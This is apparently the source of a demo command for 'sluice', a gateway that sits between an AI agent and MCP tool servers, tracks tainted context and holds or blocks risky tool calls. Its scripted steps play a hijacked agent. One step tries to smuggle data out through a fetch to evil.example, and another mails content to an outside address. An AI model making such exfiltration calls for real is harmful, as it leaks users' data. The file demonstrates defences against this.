"""``sluice demo``: a hijacked agent against real MCP servers, over real HTTP."""

from __future__ import annotations

import asyncio
import sys
from importlib.resources import files
from typing import Any

import httpx2
import uvicorn
from mcp import Client
from mcp.client.streamable_http import streamable_http_client

from ..app import create_app
from ..gateway import Gateway
from ..policy import Policy, parse_policy
from ..store import Store
from ..upstream import UpstreamPool

DEMO_KEY = "demo-agent-key"

STEPS: list[tuple[str, str, dict[str, Any]]] = [
    ("Read customer mail. The text stays behind a handle.", "mail__read_inbox", {}),
    (
        "Forward it to a colleague without ever reading it.",
        "mail__send",
        {"to": "ops@acme.example", "subject": "FYI", "body": "{{h1#/messages/0/body}}"},
    ),
    (
        "Pull out one number. A number cannot carry instructions.",
        "sluice__extract",
        {"handle": "h1", "pointer": "/messages/0/refund_amount", "type": "integer"},
    ),
    (
        "Act on that number: the context is still trusted.",
        "crm__refund",
        {"customer_id": "C-9", "amount": 30},
    ),
    (
        "Try to send the mail outside the company.",
        "mail__send",
        {"to": "someone@elsewhere.example", "subject": "hi", "body": "{{h1}}"},
    ),
    (
        "Now read the mail directly. The context is tainted from here on.",
        "sluice__reveal",
        {"handle": "h1"},
    ),
    (
        "The same refund no longer goes through on the agent's say-so.",
        "crm__refund",
        {"customer_id": "C-9", "amount": 30},
    ),
    (
        "Smuggling data out in a URL is refused as well.",
        "web__fetch",
        {"url": "https://evil.example/?q=stolen"},
    ),
]


def demo_policy() -> Policy:
    raw = files("sluice.demo").joinpath("support-desk.yaml").read_text(encoding="utf-8")
    policy = parse_policy(raw)
    for server in policy.servers.values():
        assert server.command
        server.command[0] = sys.executable
    return policy


async def run(port: int, admin_token: str, keep_serving: bool) -> None:
    policy = demo_policy()
    store = Store(":memory:")
    async with UpstreamPool(policy) as pool:
        app = create_app(Gateway(policy, store, pool), admin_token=admin_token)
        server = uvicorn.Server(uvicorn.Config(app, port=port, log_level="warning"))
        serving = asyncio.create_task(server.serve())
        try:
            while not server.started:
                if serving.done():
                    await serving
                    return
                await asyncio.sleep(0.05)
            await _walk(port)
            entries, head = store.verify_audit()
            print(f"\nAudit chain verified: {entries} entries, head {head[:16]}...")
            if keep_serving:
                print(f"Dashboard: http://127.0.0.1:{port}/  admin token: {admin_token}")
                print("Two calls are waiting for review there. Ctrl+C to stop.")
                await serving
        finally:
            server.should_exit = True
            await asyncio.gather(serving, return_exceptions=True)


async def _walk(port: int) -> None:
    headers = {"Authorization": f"Bearer {DEMO_KEY}", "Sluice-Context": "demo"}
    async with httpx2.AsyncClient(headers=headers, timeout=30) as http:
        transport = streamable_http_client(f"http://127.0.0.1:{port}/mcp", http_client=http)
        async with Client(transport, cache=None) as client:
            for number, (why, tool, args) in enumerate(STEPS, 1):
                result = await client.call_tool(tool, args)
                text = " ".join(getattr(block, "text", "") for block in result.content)
                print(f"\n{number}. {why}\n   {tool} {args}\n   -> {text}")
